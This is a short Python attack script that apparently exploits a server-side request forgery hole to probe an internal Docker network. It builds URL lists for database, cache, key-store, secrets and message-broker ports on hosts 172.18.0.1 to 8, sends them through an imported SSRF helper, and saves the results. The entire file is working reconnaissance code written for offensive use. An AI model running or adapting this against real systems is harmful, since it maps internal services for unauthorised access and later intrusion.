from ssrf84096 import *
import sys
phase=sys.argv[1]
T={}
P2=[3307,5433,27017,27018,9200,9300,11211,2379,2380,8500,8200,9092,9411,5000]
if phase=="mgmt":
    for i in range(1,9):
        for p in P2:
            T["m%d_%d"%(i,p)]="http://172.18.0.%d:%d/"%(i,p)
elif phase=="conf":
    T={
     "gw3306_root":"http://172.18.0.1:3306/",
     "gw3306_api":"http://172.18.0.1:3306/api/v1/x",
     "gw3306_probe":"http://172.18.0.1:3306/?probe=1",
     "gw3307":"http://172.18.0.1:3307/",
     "gw_mysql_x":"http://172.18.0.1:3306/mysql",
     "gw80_root":"http://172.18.0.1/",
     "gw22":"http://172.18.0.1:22/",
     "gw5432":"http://172.18.0.1:5432/",
     "gw6379":"http://172.18.0.1:6379/",
     "gw9090":"http://172.18.0.1:9090/",
     "n7_3306":"http://172.18.0.7:3306/",
     "n8_3306":"http://172.18.0.8:3306/",
     "n2_3306":"http://172.18.0.2:3306/",
     "n6_3306":"http://172.18.0.6:3306/",
     "n1_33060":"http://172.18.0.1:33060/",
     "n1_26379":"http://172.18.0.1:26379/",
    }
out=run(T,conc=4)
json.dump(out,open('/root/i84096_%s.json'%phase,'w'))
print("DONE",phase,len(out))
